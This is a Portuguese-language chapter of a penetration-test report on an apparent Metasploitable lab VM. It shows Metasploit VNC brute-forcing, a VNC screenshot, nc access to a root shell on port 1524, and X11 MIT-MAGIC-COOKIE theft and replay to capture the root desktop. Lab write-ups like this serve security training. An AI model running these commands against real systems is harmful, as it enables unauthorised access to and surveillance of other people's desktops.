[← Voltar ao Relatório Principal](../README.md)

---

# 06 — Desktop Remoto (VNC + X11)

> *"Captura completa do desktop root — como se estivéssemos sentados na frente da máquina."*

<p>
  <img src="https://img.shields.io/badge/SEVERIDADE-MÉDIA/ALTA-orange?style=for-the-badge" alt="Médio/Alto"/>
  <img src="https://img.shields.io/badge/VNC-senha_cracked-red?style=for-the-badge" alt="VNC"/>
  <img src="https://img.shields.io/badge/X11-cookie_replay-red?style=for-the-badge" alt="X11"/>
</p>

---

## Resumo

| Vetor | Método | Resultado |
|:------|:-------|:---------|
| VNC (`:0`) | Brute force da senha `password` | Screenshot completo do desktop root |
| X11 (`:0`) | Replay de MIT-MAGIC-COOKIE | Captura nativa do framebuffer |

---

## VNC — Brute Force e Captura

### Fase 1: Detecção de Autenticação

```bash
# Verificar tipo de autenticação
msf> use auxiliary/scanner/vnc/vnc_none_auth
msf> set RHOSTS 192.168.100.227
msf> run
```

**Resultado:** O servidor VNC requer autenticação clássica (sem modo `None`).

> 📄 [`logs/vnc_none_auth.txt`](../logs/vnc_none_auth.txt)

### Fase 2: Brute Force da Senha

```bash
msf> use auxiliary/scanner/vnc/vnc_login
msf> set RHOSTS 192.168.100.227
msf> run
```

```
[+] 192.168.100.227:5900 - Login Successful: :password
```

> **Senha do VNC: `password`** 🔓

> 📄 [`logs/vnc_login_guesses.txt`](../logs/vnc_login_guesses.txt)

### Fase 3: Captura do Desktop

```bash
vncsnapshot -passwd vnc_passwd.bin 192.168.100.227:0 vnc_desktop.jpg
```

### 📸 Desktop Root via VNC

![VNC Desktop Root](../assets/vnc_desktop.jpg)

> O desktop do root está completamente exposto — incluindo janelas abertas e ícones do sistema.

> Evidência: [`logs/vncsnapshot.txt`](../logs/vncsnapshot.txt)

---

## X11 — Cookie Replay + Captura Nativa

### Fase 1: Obtenção do MIT-MAGIC-COOKIE

Aproveitando a shell root via ingreslock (porta 1524), extraímos o cookie de autenticação X11:

```bash
# Via root shell na porta 1524
nc 192.168.100.227 1524
xauth list
```

```
metasploitable/unix:0  MIT-MAGIC-COOKIE-1  <cookie_hex>
```

> [`logs/xauth_list.txt`](../logs/xauth_list.txt)

### Fase 2: Replay Local do Cookie

```bash
# Adicionar o cookie localmente
xauth add 192.168.100.227:0 MIT-MAGIC-COOKIE-1 <cookie_hex>

# Capturar framebuffer nativo
xwd -root -display 192.168.100.227:0 -out x11_desktop.xwd

# Converter para PNG
convert x11_desktop.xwd x11_desktop.png
```

### 📸 Desktop via X11 (Captura Nativa)

![X11 Desktop](../assets/x11_desktop.png)

> Captura idêntica à do VNC, confirmando que ambos os métodos expõem o mesmo display `:0` do root.

> Evidência: [`logs/x11_xwd_capture.txt`](../logs/x11_xwd_capture.txt)

---


---

---

## Cadeia de Ataque

![Cadeia de Ataque - Remote Desktop](../assets/diagrams/06-desktop-remoto.png)


---

[⬅️ Anterior: Dados Expostos](05-dados-expostos.md) · [➡️ Próximo: Recomendações](07-recomendacoes.md)
